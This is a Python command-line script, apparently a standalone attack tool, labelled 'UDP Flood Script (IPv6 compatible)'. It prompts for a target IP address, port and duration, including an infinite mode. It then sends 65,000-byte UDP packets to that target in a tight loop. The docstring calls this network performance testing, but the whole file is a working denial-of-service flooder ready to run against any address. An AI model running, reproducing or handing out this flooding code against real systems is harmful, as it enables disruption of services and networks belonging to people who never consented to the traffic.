#!/usr/bin/env python3
"""
UDP Flood Script (IPv6 compatible) by £ysyOkrutnik
"""

import socket
import threading
import time
import sys
import ipaddress

print("UDP Flood Script (IPv6 compatible) by £ysyOkrutnik")


def get_input(prompt, validation_func=None):
    while True:
        try:
            value = input(prompt).strip()
            if value.lower() == "exit":
                print("Exiting...")
                sys.exit(0)

            if validation_func:
                if validation_func(value):
                    return value
                else:
                    print("Invalid input. Try again or type 'exit' to quit.")
            else:
                return value
        except KeyboardInterrupt:
            print("\nExiting...")
            sys.exit(0)


def validate_ip(ip_str):
    """Check if IP address is valid (IPv4 or IPv6)."""
    try:
        ipaddress.ip_address(ip_str)
        return True
    except ValueError:
        return False


def validate_port(port_str):
    """Check if port is an integer in range 1-65535."""
    if not port_str.isdigit():
        return False
    port = int(port_str)
    return 1 <= port <= 65535


def validate_duration(duration_str):
    """Check if duration is a non-negative number (0 = infinite)."""
    if duration_str.isdigit():
        return int(duration_str) >= 0
    try:
        return float(duration_str) >= 0
    except ValueError:
        return False


def udp_flood(target_ip, target_port, duration=5):
    """Send UDP packets continuously to test network performance."""
    sock = socket.socket(socket.AF_INET6 if ':' in target_ip else socket.AF_INET,
                         socket.SOCK_DGRAM)

    if duration == 0:
        print(f"Starting flood on {target_ip}:{target_port} (infinite)... Press Ctrl+C to stop.")
        try:
            while True:
                sock.sendto(b"A" * 65000, (target_ip, target_port))
        except KeyboardInterrupt:
            print("Stopping...")
    else:
        end_time = time.time() + duration
        print(f"Starting flood on {target_ip}:{target_port} for {duration} seconds...")
        try:
            while time.time() < end_time:
                sock.sendto(b"A" * 65000, (target_ip, target_port))
        except KeyboardInterrupt:
            print("Stopping...")

    sock.close()


def main():
    # Get validated inputs
    ip = get_input("Enter target IP address: ", validate_ip)
    port = int(get_input("Enter target port number: ", validate_port))
    duration_input = get_input("Enter test duration in seconds (0 = infinite, default=5): ",
                               lambda x: validate_duration(x) or x == "")
    duration = float(duration_input) if duration_input else 5

    udp_flood(ip, port, duration)


if __name__ == "__main__":
    main()
